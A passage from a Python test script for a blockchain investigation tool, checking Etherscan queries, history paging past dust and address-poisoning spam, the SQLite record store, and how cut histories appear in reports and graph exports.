    es72.get_txs(A72, "eth", 1000, startblock=21000000)
    check("an incremental read carries startblock", sent72[0] == dict(today72, action="txlist", startblock="21000000"),
          str(sent72))
    del sent72[:]
    es72.get_txs(A72, "eth", 50000)
    check("offset is clamped to Etherscan's 1,000-row page", sent72[0]["offset"] == "1000", str(sent72))
    try:
        es72.get_txs(A72, "eth", 1000, "desc", 5)
        positional72 = False
    except TypeError:
        positional72 = True
    check("the block bounds are keyword-only (old positional calls cannot pass them by accident)", positional72)
finally:
    (requests72.get, config72.ETHERSCAN_API_KEY, config72.CACHE_DB, http72.FRESH, es72.MIN_INTERVAL) = state72
    shutil.rmtree(tmp72, ignore_errors=True)

section("76. EVM native history pages back past dust, up to --history-pages, and says when it is cut (add-evm-history-paging 1.3)")
from chainrecon import trace as trace73, analysis as analysis73, prices as prices73
from chainrecon.fetchers import etherscan as es73
SEED73 = "0x" + "b7" * 20
SPAM73 = "0x" + "d5" * 20
WEI73 = 10 ** 18


def raw73(n, frm, to, wei, block, ts=None, **extra):
    return dict({"from": frm, "to": to, "value": str(wei), "blockNumber": str(block),
                 "timeStamp": str(ts if ts is not None else 1_700_000_000 + block), "hash": f"0x{n:064x}",
                 "isError": "0"}, **extra)


# Bybit shape: 40 payouts of 10,000 ETH (blocks 100-139), then 982 dust rows (blocks 200-1181)
PAYEES73 = ["0x" + f"{i:040x}" for i in range(1, 41)]
BYBIT73 = [raw73(i, SEED73, PAYEES73[i], 10_000 * WEI73, 100 + i) for i in range(40)]
BYBIT73 += [raw73(1000 + i, SPAM73, SEED73, WEI73 // 10_000, 200 + i) for i in range(982)]


def server73(history, calls):
    """A txlist that honours endblock and offset, newest first."""
    def get(address, chain="eth", limit=1000, sort="desc", *, startblock=None, endblock=None):
        calls.append(endblock)
        rows = [t for t in history if endblock is None or int(t["blockNumber"]) <= endblock]
        rows.sort(key=lambda t: int(t["blockNumber"]), reverse=True)
        return rows[:limit]
    return get


def no_internal73(address, chain="eth", limit=1000, sort="desc", *, startblock=None, endblock=None):
    return []


saved73 = (es73.get_txs, es73.get_internal_txs, chains.USE_STORE, chains.HISTORY_PAGES, prices73.native_price)
try:
    chains.USE_STORE, chains.HISTORY_PAGES = False, 5
    prices73.native_price = lambda chain: None
    calls73 = []
    es73.get_txs, es73.get_internal_txs = server73(BYBIT73, calls73), no_internal73
    rows73, hist73 = chains._evm_native(SEED73, "eth", 1000)
    check("Bybit shape: two txlist calls, the second below the lowest block of the first",
          calls73 == [None, 122], str(calls73))
    check("Bybit shape: all 1022 rows read once, the history is complete and not cut",
          hist73.rows == 1022 and len({r["hash"] for r in rows73}) == 1022 and hist73.complete and not hist73.cut,
          str(hist73))
    check("Bybit shape: dust counted (982), block range and oldest date recorded",
          hist73.dust == 982 and hist73.oldest_block == 100 and hist73.newest_block == 1181
          and hist73.oldest_ts == 1_700_000_100 and hist73.pages == 2, str(hist73))
    del calls73[:]
    out73 = chains.flows(SEED73, "eth", 50)
    check("Bybit shape: flows lists all 40 payees", sorted(o for o, _, _ in out73) == sorted(PAYEES73),
          f"{len(out73)} recipients")
    g73 = trace73.build_graph(SEED73, "eth", 1, 3)
    kids73 = {e["target"] for e in g73["edges"] if e["source"] == SEED73} if g73.get("edges") \
        and "source" in g73["edges"][0] else {e.get("to") for e in g73.get("edges", [])}
    check("Bybit shape: a branching-3 graph follows three of the payees",
          len(kids73 & set(PAYEES73)) == 3, str(kids73))
    t73 = analysis73.timeline(SEED73, "eth")
    check("dust is counted, not hidden: timeline skips the 982 dust rows", t73["dust_skipped"] == 982, str(t73.get("dust_skipped")))

    # endless dust: every page is a full page of new dust below the cursor
    calls73b = []

    def endless73(address, chain="eth", limit=1000, sort="desc", *, startblock=None, endblock=None):
        calls73b.append(endblock)
        top = 10_000_000 if endblock is None else endblock - 1
        return [raw73(top - i, SPAM73, SEED73, 1, top - i) for i in range(limit)]
    es73.get_txs = endless73
    rows73b, hist73b = chains._evm_native(SEED73, "eth", 1000)
    check("endless dust: stops at exactly HISTORY_PAGES (5) calls", len(calls73b) == 5, str(calls73b))
    check("endless dust: cut with pages=5, rows=5000, dust=5000",
          hist73b.cut and not hist73b.complete and (hist73b.pages, hist73b.rows, hist73b.dust) == (5, 5000, 5000),
          str(hist73b))
    chains.HISTORY_PAGES = 2
    del calls73b[:]
    chains._evm_native(SEED73, "eth", 1000)
    check("the page cap is read at call time (HISTORY_PAGES = 2 → 2 calls)", len(calls73b) == 2, str(calls73b))
    chains.HISTORY_PAGES = 5

    # busy wallet: a full first page of rows that count
    calls73c = []
    BUSY73 = [raw73(i, SEED73, PAYEES73[i % 40], WEI73, 5000 - i) for i in range(1000)]
    es73.get_txs = server73(BUSY73 + [raw73(9000 + i, SEED73, PAYEES73[0], WEI73, 100 + i) for i in range(500)], calls73c)
    rows73c, hist73c = chains._evm_native(SEED73, "eth", 1000)
    check("busy wallet: one call, not cut, not complete", calls73c == [None] and not hist73c.cut
          and not hist73c.complete and hist73c.rows == 1000, f"{calls73c[:3]} {hist73c}")
    calls73c2 = []
    es73.get_txs = server73([raw73(i, SEED73, SPAM73, 1, 9000 - i) for i in range(1000)]
                            + [raw73(20000 + i, SPAM73, SEED73, 1, 100 + i) for i in range(10)], calls73c2)
    rows73c2, hist73c2 = chains._evm_native(SEED73, "eth", 1000)
    check("the address's own sends count whatever the value (a page of 1-wei sends needs no page 2)",
          calls73c2 == [None] and hist73c2.dust == 0 and not hist73c2.cut, f"{calls73c2} {hist73c2}")

    # a fetcher that accepts endblock but ignores it (a reference-case replay)
    calls73d = []
    SAME73 = [raw73(i, SPAM73, SEED73, 1, 7000 - i) for i in range(1000)]

    def same73(address, chain="eth", limit=1000, sort="desc", *, startblock=None, endblock=None):
        calls73d.append(endblock)
        return list(SAME73)
    es73.get_txs = same73
    rows73d, hist73d = chains._evm_native(SEED73, "eth", 1000)
    check("same full page ignoring endblock: ends after page 2 by de-duplication, marked cut",
          len(calls73d) == 2 and hist73d.cut and hist73d.rows == 1000, f"{calls73d} {hist73d}")

    # internal transfers: one transaction can hold several, de-duplicated by trace, not by hash
    def internal73(address, chain="eth", limit=1000, sort="desc", *, startblock=None, endblock=None):
        return [raw73(1, SPAM73, SEED73, WEI73, 50, traceId="0_1"), raw73(1, SPAM73, SEED73, WEI73, 50, traceId="0_2")]
    es73.get_txs, es73.get_internal_txs = server73([], []), internal73
    rows73e, hist73e = chains._evm_native(SEED73, "eth", 1000)
    check("two internal transfers in one transaction are both kept",
          len(rows73e) == 2 and all(r.get("internal") for r in rows73e) and hist73e.complete, str(hist73e))

    # old-signature stubs (no endblock keyword) still work for short histories
    es73.get_txs = lambda address, chain="eth", limit=1000, sort="desc": BYBIT73[:3]
    es73.get_internal_txs = lambda address, chain="eth", limit=1000, sort="desc": []
    rows73f, hist73f = chains._evm_native(SEED73, "eth", 1000)
    check("a stub without endblock that returns a short page: one call, complete", len(rows73f) == 3 and hist73f.complete)
    rows73g, hist73g = chains._evm_native(SEED73, "eth", 1000, oldest=True)
    check("the oldest-first read stays one page", len(rows73g) == 3 and hist73g.pages == 1 and not hist73g.cut)
finally:
    (es73.get_txs, es73.get_internal_txs, chains.USE_STORE, chains.HISTORY_PAGES, prices73.native_price) = saved73

section("77. The store keeps what an EVM native read covered: blocks, pages, cut (add-evm-history-paging 2.1)")
real74 = store.DB_PATH
saved74 = (es73.get_txs, es73.get_internal_txs, chains.USE_STORE, chains.OFFLINE, chains.FORCE_FRESH,
           chains.HISTORY_PAGES, prices73.native_price)
store.DB_PATH = Path60(tempfile.mkdtemp(prefix="cr74-")) / "transfers.sqlite"
try:
    # a store as version 9 left it: fetched has no history columns
    store._conn().close()
    c74 = sqlite62.connect(store.DB_PATH)
    c74.executescript("""
        DROP TABLE fetched;
        CREATE TABLE fetched (chain TEXT NOT NULL, address TEXT NOT NULL, asset TEXT NOT NULL DEFAULT '',
            fetched_at INTEGER, rows INTEGER, complete INTEGER, PRIMARY KEY (chain, address, asset));
        INSERT INTO fetched VALUES ('eth','0xold','',1,3,1);
        PRAGMA user_version=9;
    """)
    c74.commit()
    c74.close()
    old74 = store.history("eth", "0xold")
    c74 = sqlite62.connect(store.DB_PATH)
    cols74 = [r[1] for r in c74.execute("PRAGMA table_info(fetched)")]
    c74.close()
    check("old store: fetched gains newest_block, oldest_block, pages, cut, dust, oldest_ts",
          set(store.HISTORY_COLUMNS) <= set(cols74), str(cols74))
    check("an old record still loads: rows and complete kept, no block info, no cut",
          old74 is not None and old74["rows"] == 3 and old74["complete"] is True
          and old74["newest_block"] is None and old74["cut"] is None, str(old74))
    check("an address never fetched has no record", store.history("eth", "0xnever") is None)

    cut74 = chains.History(pages=5, rows=5000, dust=5000, oldest_ts=1_700_000_200,
                           oldest_block=200, newest_block=5199, cut=True, complete=False)
    store.save("eth", SEED73, [], "", complete=True, history=cut74)
    rec74 = store.history("eth", SEED73)
    check("a cut record round-trips: pages, rows, dust, blocks, oldest date, cut",
          rec74 and (rec74["pages"], rec74["dust"], rec74["oldest_block"], rec74["newest_block"],
                     rec74["oldest_ts"], rec74["cut"]) == (5, 5000, 200, 5199, 1_700_000_200, True),
          str(rec74))
    check("complete comes from the record, not from the row count",
          rec74["complete"] is False and not store.is_complete("eth", SEED73), str(rec74))
    store.save("btc", "bc1qnohist", [], complete=True)
    check("a read without a History (not EVM native) keeps complete and has no block info",
          store.history("btc", "bc1qnohist")["complete"] is True
          and store.history("btc", "bc1qnohist")["cut"] is None)

    # chains.transfers stores the History of the read it made
    chains.USE_STORE, chains.OFFLINE, chains.FORCE_FRESH, chains.HISTORY_PAGES = True, False, False, 5
    prices73.native_price = lambda chain: None
    es73.get_txs, es73.get_internal_txs = server73(BYBIT73, []), no_internal73
    rows74 = chains.transfers(SEED73, "eth", limit=1000, fresh=True)
    rec74b = store.history("eth", SEED73)
    check("a Bybit-shape read is stored complete with its two pages and its block range",
          len(rows74) == 1022 and rec74b["complete"] is True and rec74b["cut"] is False
          and (rec74b["pages"], rec74b["oldest_block"], rec74b["newest_block"], rec74b["dust"])
          == (2, 100, 1181, 982), str(rec74b))
    SAME74 = [raw73(i, SPAM73, SEED73, 1, 7000 - i) for i in range(1000)]
    es73.get_txs = lambda address, chain="eth", limit=1000, sort="desc", *, startblock=None, endblock=None: list(SAME74)
    chains.transfers(SEED73, "eth", limit=1000, fresh=True)
    rec74c = store.history("eth", SEED73)
    check("a full page that never ends is stored cut and not complete",
          rec74c["cut"] is True and rec74c["complete"] is False, str(rec74c))
finally:
    store.DB_PATH = real74
    (es73.get_txs, es73.get_internal_txs, chains.USE_STORE, chains.OFFLINE, chains.FORCE_FRESH,
     chains.HISTORY_PAGES, prices73.native_price) = saved74

section("78. A stale EVM history is extended from its newest block; --offline and --fresh (add-evm-history-paging 2.2)")
real75 = store.DB_PATH
saved75 = (es73.get_txs, es73.get_internal_txs, chains.USE_STORE, chains.OFFLINE, chains.FORCE_FRESH,
           chains.HISTORY_PAGES, prices73.native_price)
store.DB_PATH = Path60(tempfile.mkdtemp(prefix="cr75-")) / "transfers.sqlite"


def server75(history, calls):
    """A txlist that honours startblock, endblock and offset, newest first."""
    def get(address, chain="eth", limit=1000, sort="desc", *, startblock=None, endblock=None):
        calls.append((startblock, endblock))
        rows = [t for t in history if (endblock is None or int(t["blockNumber"]) <= endblock)
                and (startblock is None or int(t["blockNumber"]) >= startblock)]
        rows.sort(key=lambda t: int(t["blockNumber"]), reverse=True)
        return rows[:limit]
    return get


def dead75(*a, **k):
    raise AssertionError("no request may be made")


def age75(seconds):
    c = sqlite62.connect(store.DB_PATH)
    c.execute("UPDATE fetched SET fetched_at = fetched_at - ?", (seconds,))
    c.commit()
    c.close()


try:
    chains.USE_STORE, chains.OFFLINE, chains.FORCE_FRESH, chains.HISTORY_PAGES = True, False, False, 5
    prices73.native_price = lambda chain: None
    # 40 payouts (blocks 100-139) under 6000 dust rows (blocks 200-6199): five pages read, cut
    HIST75 = list(BYBIT73[:40]) + [raw73(10_000 + i, SPAM73, SEED73, 1, 200 + i) for i in range(6000)]
    calls75 = []
    es73.get_txs, es73.get_internal_txs = server75(HIST75, calls75), no_internal73
    first75 = chains.transfers(SEED73, "eth", limit=1000)
    rec75 = store.history("eth", SEED73)
    check("first read: five pages (boundary blocks read twice, 4996 rows), cut, newest block 6199",
          len(calls75) == 5 and rec75["cut"] and rec75["pages"] == 5 and rec75["newest_block"] == 6199
          and len(first75) == 4996, f"{calls75[:2]} {rec75}")

    # within 24 hours: stored rows, no request
    es73.get_txs = es73.get_internal_txs = dead75
    again75 = chains.transfers(SEED73, "eth", limit=1000)
    check("a fresh record is served from the store without a request", len(again75) == 4996)

    # offline: the same rows and the same cut, zero calls, even when the record is old
    age75(2 * 86400)
    chains.OFFLINE = True
    off75 = chains.transfers(SEED73, "eth", limit=1000)
    cut75 = chains.history_cut(SEED73, "eth")
    check("--offline: same rows and the same cut, no request",
          len(off75) == 4996 and cut75 and (cut75["pages"], cut75["rows"], cut75["dust"]) == (5, 4996, 4996),
          str(cut75))
    chains.OFFLINE = False

    # stale: only blocks from the stored newest one on are read; stored rows kept
    NEW75 = [raw73(20_000 + i, "0x" + "e1" * 20, SEED73, 3 * WEI73, 7000 + i) for i in range(3)]
    HIST75 += NEW75
    calls75 = []
    es73.get_txs, es73.get_internal_txs = server75(HIST75, calls75), no_internal73
    ext75 = chains.transfers(SEED73, "eth", limit=1000)
    rec75b = store.history("eth", SEED73)
    check("stale record: the first call starts at the stored newest block (6199)",
          calls75 and calls75[0] == (6199, None), str(calls75))
    check("stale record: one short page, the result holds old and new rows",
          len(calls75) == 1 and len(ext75) == 4999
          and {r["hash"] for r in ext75} >= {t["hash"] for t in NEW75}, f"{len(ext75)} {calls75}")
    check("extended record: newest block moves up, oldest block, pages and cut stay",
          rec75b["newest_block"] == 7002 and rec75b["oldest_block"] == rec75["oldest_block"]
          and rec75b["pages"] == 5 and rec75b["cut"] is True and rec75b["complete"] is False, str(rec75b))

    # stale again, with more than five pages of new rows: a gap, the record is cut there
    MORE75 = [raw73(30_000 + i, SPAM73, SEED73, 1, 8000 + i) for i in range(6000)]
    HIST75 += MORE75
    age75(2 * 86400)
    calls75 = []
    es73.get_txs = server75(HIST75, calls75)
    gap75 = chains.transfers(SEED73, "eth", limit=1000)
    rec75c = store.history("eth", SEED73)
    check("an increment cut at the page cap: every call starts at 7002, five of them",
          len(calls75) == 5 and all(c[0] == 7002 for c in calls75), str(calls75[:2]))
    check("a cut increment: the record is cut at the gap, stored rows still returned",
          rec75c["cut"] is True and rec75c["pages"] == 5 and rec75c["oldest_block"] == 9004
          and rec75c["newest_block"] == 13999 and len(gap75) == 9995, f"{rec75c} {len(gap75)}")

    # --fresh: read again from the newest block down, no startblock, the record replaced
    calls75 = []
    es73.get_txs = server75(HIST75, calls75)
    chains.FORCE_FRESH, chains.HISTORY_PAGES = True, 10
    chains.transfers(SEED73, "eth", limit=1000)
    rec75d = store.history("eth", SEED73)
    check("--fresh: the first call has no startblock; up to 10 pages; the record replaced",
          calls75[0] == (None, None) and len(calls75) == 10 and rec75d["pages"] == 10
          and rec75d["newest_block"] == 13999, f"{calls75[:2]} {rec75d}")
    check("history_cut is None for a history never read and for a token",
          chains.history_cut("0x" + "00" * 20, "eth") is None and chains.history_cut(SEED73, "eth", "*") is None)
finally:
    store.DB_PATH = real75
    (es73.get_txs, es73.get_internal_txs, chains.USE_STORE, chains.OFFLINE, chains.FORCE_FRESH,
     chains.HISTORY_PAGES, prices73.native_price) = saved75

# ---------------------------------------------------------------- add-evm-history-paging 3.1
section("79. --history-pages and the web's pages: bounds 1-20, the cap reaches the reader (add-evm-history-paging 3.1)")
from typer.testing import CliRunner as Runner76
from chainrecon import cli as cli76, webapp as web76, trace as trace76, report as report76
saved76 = (chains.HISTORY_PAGES, trace76.build_graph, report76.build)
try:
    run76 = Runner76()
    for bad76 in ("0", "21"):
        r76 = run76.invoke(cli76.app, ["--history-pages", bad76, "label", "0x" + "ab" * 20])
        check(f"--history-pages {bad76}: exits non-zero naming 1-20",
              r76.exit_code != 0 and "from 1 to 20" in " ".join(r76.output.split()), r76.output[-300:])
    r76 = run76.invoke(cli76.app, ["--history-pages", "12", "label", "0x" + "ab" * 20])
    check("--history-pages 12 sets chains.HISTORY_PAGES", chains.HISTORY_PAGES == 12, r76.output[-300:])
    chains.HISTORY_PAGES = 5
    check("default cap is 5", chains.history_pages() == 5)

    seen76 = []
    def graph76(addr, chain, depth, branching, asset=None, direction="out"):
        seen76.append(chains.history_pages())
        return {"nodes": [], "edges": []}
    trace76.build_graph = graph76
    def build76(addr, chain, depth, branching, asset=None):
        seen76.append(chains.history_pages())
        raise ValueError("stub")
    report76.build = build76
    c76 = web76.create_app().test_client()
    A76 = "0x" + "ab" * 20
    for q76 in ("50", "0", "x", "-3"):
        r = c76.get(f"/api/trace?address={A76}&chain=eth&pages={q76}")
        check(f"/api/trace?pages={q76} -> 400 JSON naming 1 to 20",
              r.status_code == 400 and "1 to 20" in (r.get_json() or {}).get("error", ""), r.data[:200])
    r = c76.get(f"/api/report?address={A76}&chain=eth&pages=21")
    check("/api/report?pages=21 -> 400 JSON", r.status_code == 400 and "error" in (r.get_json() or {}))
    check("a refused pages never reached the reader", seen76 == [], str(seen76))
    r = c76.get(f"/api/trace?address={A76}&chain=eth&pages=7")
    check("/api/trace?pages=7 reaches the reader as cap 7", r.status_code == 200 and seen76 == [7], str(seen76))
    c76.get(f"/api/report?address={A76}&chain=eth&pages=9")
    check("/api/report?pages=9 reaches the reader as cap 9", seen76[-1:] == [9], str(seen76))
    c76.get(f"/api/trace?address={A76}&chain=eth")
    check("no pages: the process default (5); a request's cap does not stay behind",
          seen76[-1:] == [5] and chains.history_pages() == 5 and chains.HISTORY_PAGES == 5, str(seen76))
finally:
    chains.HISTORY_PAGES, trace76.build_graph, report76.build = saved76

# ---------------------------------------------------------------- add-evm-history-paging 3.2
section("80. A cut history is said in the tree, the graph, the web page and the exports (add-evm-history-paging 3.2)")
from rich.console import Console as Console77
from xml.etree import ElementTree as ET77
from chainrecon import export as export77
SEED77 = "0x" + "c3" * 20
saved77 = (es73.get_txs, es73.get_internal_txs, chains.USE_STORE, chains.OFFLINE, chains.FORCE_FRESH,
           chains.HISTORY_PAGES, prices73.native_price, dict(chains._READS))


def tree77(addr):
    c = Console77(record=True, width=400, file=io.StringIO())
    c.print(trace73.build_tree(addr, "eth", 1, 3))
    return " ".join(c.export_text().split())


def endless77(address, chain="eth", limit=1000, sort="desc", *, startblock=None, endblock=None):
    if address.lower() != SEED77:
        return []
    top = 10_000_000 if endblock is None else endblock - 1
    return [raw73(top - i, SPAM73, SEED77, 1, top - i, ts=1_740_200_000) for i in range(limit)]


try:
    chains.USE_STORE, chains.OFFLINE, chains.FORCE_FRESH, chains.HISTORY_PAGES = False, False, False, 5
    prices73.native_price = lambda chain: None
    chains._READS.clear()
    es73.get_txs, es73.get_internal_txs = server73(BYBIT73, []), no_internal73
    t77 = tree77(SEED73)
    g77 = trace73.build_graph(SEED73, "eth", 1, 3)
    check("Bybit shape: no cut note in the tree, none on the graph",
          "history cut" not in t77 and g77["history_cut"] == []
          and not any(n.get("history_cut") for n in g77["nodes"]), t77[:300])

    es73.get_txs = endless77
    t77 = tree77(SEED77)
    check("endless dust: the tree says how far the read went",
          "history cut: read 5 pages (5000 transactions, 5000 of them dust) back to 2025-02-22" in t77
          and "raise --history-pages" in t77, t77[:400])
    g77 = trace73.build_graph(SEED77, "eth", 1, 3)
    root77 = next(n for n in g77["nodes"] if n["root"])
    c77 = root77.get("history_cut") or {}
    check("the graph node carries the cut: pages, rows, dust, oldest date, note",
          (c77.get("pages"), c77.get("rows"), c77.get("dust"), c77.get("oldest_date")) == (5, 5000, 5000, "2025-02-22")
          and c77.get("note", "").startswith("history cut: read 5 pages"), str(c77))
    check("the graph lists the cut address at the top level",
          [c["address"] for c in g77["history_cut"]] == [SEED77] and g77["history_cut"][0]["dust"] == 5000,
          str(g77["history_cut"]))

    gexf77 = ET77.fromstring(export77.render(g77, "eth", "gexf"))
    vals77 = [a.get("value") for a in gexf77.iter("{http://gexf.net/1.3}attvalue") if a.get("for") == "history_cut"] \
        or [a.get("value") for a in gexf77.iter() if a.tag.endswith("attvalue") and a.get("for") == "history_cut"]
    check("GEXF: the node has a history_cut attribute", "5 pages, 5000 tx, 5000 dust, back to 2025-02-22" in vals77,
          str(vals77))
    gml77 = export77.render(g77, "eth", "graphml")
    check("GraphML: a history_cut key and the node's value",
          'attr.name="history_cut"' in gml77 and "5 pages, 5000 tx, 5000 dust, back to 2025-02-22" in gml77)
    g77["edges"].append({"from": SEED77, "to": SPAM73, "value": 1, "tx": 1, "usd": None})
    csv77 = list(csv.reader(io.StringIO(export77.render(g77, "eth", "csv"))))
    check("CSV: from_history_cut / to_history_cut columns, the cut end filled",
          csv77[1][csv77[0].index("from_history_cut")].startswith("5 pages, 5000 tx")
          and csv77[1][csv77[0].index("to_history_cut")] == "", str(csv77))

    # the store answers when this process has not read the address (offline, another run)
    chains._READS.clear()
    check("not read here and the store off: no cut claimed", chains.history_cut(SEED77, "eth") is None)

    html77 = (Path(__file__).parent / "src/chainrecon/web/index.html").read_text(encoding="utf-8")
    check("web: the node tooltip and the banner show the note, escaped",
          "n.history_cut.note" in html77 and "esc(c.note)" in html77 and 'id="cutBanner"' in html77)
finally:
    (es73.get_txs, es73.get_internal_txs, chains.USE_STORE, chains.OFFLINE, chains.FORCE_FRESH,
     chains.HISTORY_PAGES, prices73.native_price, reads77) = saved77
    chains._READS.clear(); chains._READS.update(reads77)

# ---------------------------------------------------------------- add-evm-history-paging 3.3
section("81. Case files list the histories that were cut (add-evm-history-paging 3.3)")
import json as json78
from chainrecon import report as report78, assess as assess78, freeze as freeze78
dir78 = Path(tempfile.mkdtemp(prefix="cr78-"))
saved78 = (es73.get_txs, es73.get_internal_txs, chains.USE_STORE, chains.OFFLINE, chains.FORCE_FRESH,
           chains.HISTORY_PAGES, prices73.native_price, dict(chains._READS), chains.balance,
           assess78.assess, freeze78.check, freeze78.stored)
try:
    chains.USE_STORE, chains.OFFLINE, chains.FORCE_FRESH, chains.HISTORY_PAGES = False, False, False, 5
    prices73.native_price = lambda chain: None
    chains.balance = lambda address, chain="eth": 0.0
    assess78.assess = lambda *a, **k: {"assessment": "fixture", "risk": 0, "confidence": "low"}
    freeze78.check = lambda *a, **k: []
    freeze78.stored = lambda *a, **k: []
    chains._READS.clear()
    es73.get_txs, es73.get_internal_txs = endless77, no_internal73
    p78 = report78.generate(SEED77, "eth", 2, 3, dir78)
    js78 = json78.loads(p78["json"].read_text(encoding="utf-8"))
    md78 = p78["md"].read_text(encoding="utf-8")
    html78 = p78["html"].read_text(encoding="utf-8")
    c78 = (js78.get("history_cut") or [{}])[0]
    check("report JSON lists the cut address with pages, rows, dust and oldest date",
          len(js78.get("history_cut") or []) == 1 and c78.get("address") == SEED77
          and (c78.get("pages"), c78.get("rows"), c78.get("dust"), c78.get("oldest_date")) == (5, 5000, 5000, "2025-02-22"),
          str(js78.get("history_cut")))
    line78 = "5 pages, 5000 transactions, 5000 of them dust, back to 2025-02-22"
    check("report MD has a History cut section with the address and numbers",
          "## History cut" in md78 and SEED77 in md78.split("## History cut")[1] and line78 in md78, md78[:600])
    check("report HTML has a History cut section", "<h2>History cut</h2>" in html78 and line78 in html78)
    check("the tree text in the case file carries the cut line", "history cut: read 5 pages" in js78["tree_text"])

    chains._READS.clear()
    es73.get_txs = server73(BYBIT73, [])
    p78b = report78.generate(SEED73, "eth", 1, 3, dir78)
    js78b = json78.loads(p78b["json"].read_text(encoding="utf-8"))
    check("a run without a cut: empty list, no section in MD or HTML",
          js78b["history_cut"] == [] and "History cut" not in p78b["md"].read_text(encoding="utf-8")
          and "History cut" not in p78b["html"].read_text(encoding="utf-8"), str(js78b["history_cut"]))
finally:
    (es73.get_txs, es73.get_internal_txs, chains.USE_STORE, chains.OFFLINE, chains.FORCE_FRESH,
     chains.HISTORY_PAGES, prices73.native_price, reads78, chains.balance,
     assess78.assess, freeze78.check, freeze78.stored) = saved78
    chains._READS.clear(); chains._READS.update(reads78)

# ---------------------------------------------------------------- add-erc20-history-paging 1.1
section("82. Etherscan tokentx takes contractaddress and a block cursor; page 1 is today's query (add-erc20-history-paging 1.1)")
sent82 = []


def get82(url, params=None, timeout=None):
    sent82.append(dict(params))
    return Resp72()


state82 = (requests72.get, config72.ETHERSCAN_API_KEY, config72.CACHE_DB, http72.FRESH, es72.MIN_INTERVAL)
tmp82 = tempfile.mkdtemp()
try:
    requests72.get, config72.ETHERSCAN_API_KEY = get82, "k82"
    config72.CACHE_DB, http72.FRESH, es72.MIN_INTERVAL = os.path.join(tmp82, "cache.sqlite"), True, 0
    A82 = "0x" + "82" * 20
    USDT82 = "0xdac17f958d2ee523a2206206994597c13d831ec7"
    today82 = {"chainid": config72.CHAINS["eth"], "apikey": "k82", "module": "account", "action": "tokentx",
               "address": A82, "startblock": "0", "endblock": "99999999", "page": "1", "offset": "1000",
               "sort": "desc"}
    es72.get_token_txs(A82, "eth", limit=1000)
    es72.get_token_txs(A82, "eth", 1000)
    check("an all-token page 1 sends exactly today's tokentx query (old callers unchanged)",
          sent82 == [today82, today82], str(sent82))
    del sent82[:]
    es72.get_token_txs(A82, "eth", 1000, contract=USDT82)
    check("a one-token read carries contractaddress and nothing else changes",
          sent82 == [dict(today82, contractaddress=USDT82)], str(sent82))
    del sent82[:]
    es72.get_token_txs(A82, "eth", 1000, contract=USDT82, endblock=4199)
    es72.get_token_txs(A82, "eth", 1000, endblock=4199)
    check("page 2 carries endblock (with and without the contract filter)",
          sent82 == [dict(today82, contractaddress=USDT82, endblock="4199"), dict(today82, endblock="4199")],
          str(sent82))
    del sent82[:]
    es72.get_token_txs(A82, "eth", 1000, contract=USDT82, startblock=21000000)
    check("an incremental token read carries startblock",
          sent82 == [dict(today82, contractaddress=USDT82, startblock="21000000")], str(sent82))
    try:
        es72.get_token_txs(A82, "eth", 1000, "desc", USDT82)
        positional82 = False
    except TypeError:
        positional82 = True
    check("contract and block bounds are keyword-only", positional82)
finally:
    (requests72.get, config72.ETHERSCAN_API_KEY, config72.CACHE_DB, http72.FRESH, es72.MIN_INTERVAL) = state82
    shutil.rmtree(tmp82, ignore_errors=True)

# ---------------------------------------------------------------- add-erc20-history-paging 1.2
section("83. ERC-20 history pages back past poisoning spam; zero-value and fake tokens do not count (add-erc20-history-paging 1.2)")
from chainrecon import assets as assets83
SEED83 = "0x" + "e3" * 20
USDT83 = "0xdac17f958d2ee523a2206206994597c13d831ec7"
FAKE83 = "0x" + "fa" * 20
PAYEES83 = ["0x" + f"{i + 0x8300:040x}" for i in range(30)]
LOOK83 = ["0x" + f"{i + 0x5300:040x}" for i in range(30)]


def tok83(n, frm, to, units, block, contract=USDT83, symbol="USDT", name="Tether USD", dec=6):
    return {"from": frm, "to": to, "value": str(int(units * 10 ** dec)), "blockNumber": str(block),
            "timeStamp": str(1_700_000_000 + block), "hash": f"0x{n:064x}", "contractAddress": contract,
            "tokenSymbol": symbol, "tokenName": name, "tokenDecimal": str(dec)}


# 30 real outflows of 10,000 USDT (blocks 100-129); then 2,500 zero-value USDT transferFrom rows
# (blocks 200-2699; half "from" the address to look-alikes, as poisoning calls make them, half to it);
# then 1,500 transfers of a fake "USDT" "from" the address (blocks 2700-4199)
POISON83 = [tok83(i, SEED83, PAYEES83[i], 10_000, 100 + i) for i in range(30)]
POISON83 += [tok83(1000 + i, SEED83, LOOK83[i % 30], 0, 200 + i) if i % 2 == 0
             else tok83(1000 + i, LOOK83[i % 30], SEED83, 0, 200 + i) for i in range(2500)]
POISON83 += [tok83(5000 + i, SEED83, LOOK83[i % 30], 10_000, 2700 + i, contract=FAKE83) for i in range(1500)]


def server83(history, calls):
    """A tokentx that honours contractaddress, endblock and offset, newest first."""
    def get(address, chain="eth", limit=1000, sort="desc", *, contract=None, startblock=None, endblock=None):
        calls.append({"contract": contract, "startblock": startblock, "endblock": endblock})
        rows = [t for t in history if (contract is None or t["contractAddress"] == contract)
                and (endblock is None or int(t["blockNumber"]) <= endblock)
                and (startblock is None or int(t["blockNumber"]) >= startblock)]
        rows.sort(key=lambda t: int(t["blockNumber"]), reverse=True)
        return rows[:limit]
    return get


saved83 = (es73.get_token_txs, chains.USE_STORE, chains.HISTORY_PAGES)
try:
    chains.USE_STORE, chains.HISTORY_PAGES = False, 5
    calls83 = []
    es73.get_token_txs = server83(POISON83, calls83)
    rows83, hist83 = chains._evm_token(SEED83, "eth", USDT83, 1000)
    check("poisoned USDT, one-token read: every call carries contractaddress, 3 pages by block cursor",
          [c["contract"] for c in calls83] == [USDT83] * 3 and [c["endblock"] for c in calls83] == [None, 1700, 701],
          str(calls83))
    check("poisoned USDT: complete, not cut; 2,530 rows, the 2,500 zero-value ones (also those 'from' it) are dust",
          hist83.complete and not hist83.cut and (hist83.pages, hist83.rows, hist83.dust) == (3, 2530, 2500)
          and hist83.oldest_block == 100 and hist83.newest_block == 2699, str(hist83))
    check("poisoned USDT: no fake-token row in a one-token read", all(r["contract"] == USDT83 for r in rows83))
    out83 = chains.flows(SEED83, "eth", 50, "out", 1000, asset=assets83.resolve_asset("usdt", "eth"))
    real83 = {o: v for o, v, _ in out83 if o in PAYEES83}
    check("poisoned USDT: flows lists all 30 recipients with 10,000 USDT each",
          len(real83) == 30 and all(abs(v - 10_000) < 1e-6 for v in real83.values()), f"{len(real83)} {out83[:3]}")

    del calls83[:]
    rows83b, hist83b = chains._evm_token(SEED83, "eth", None, 1000)
    check("poisoned, all-token read: no contractaddress, 5 pages, reaches the real transfers",
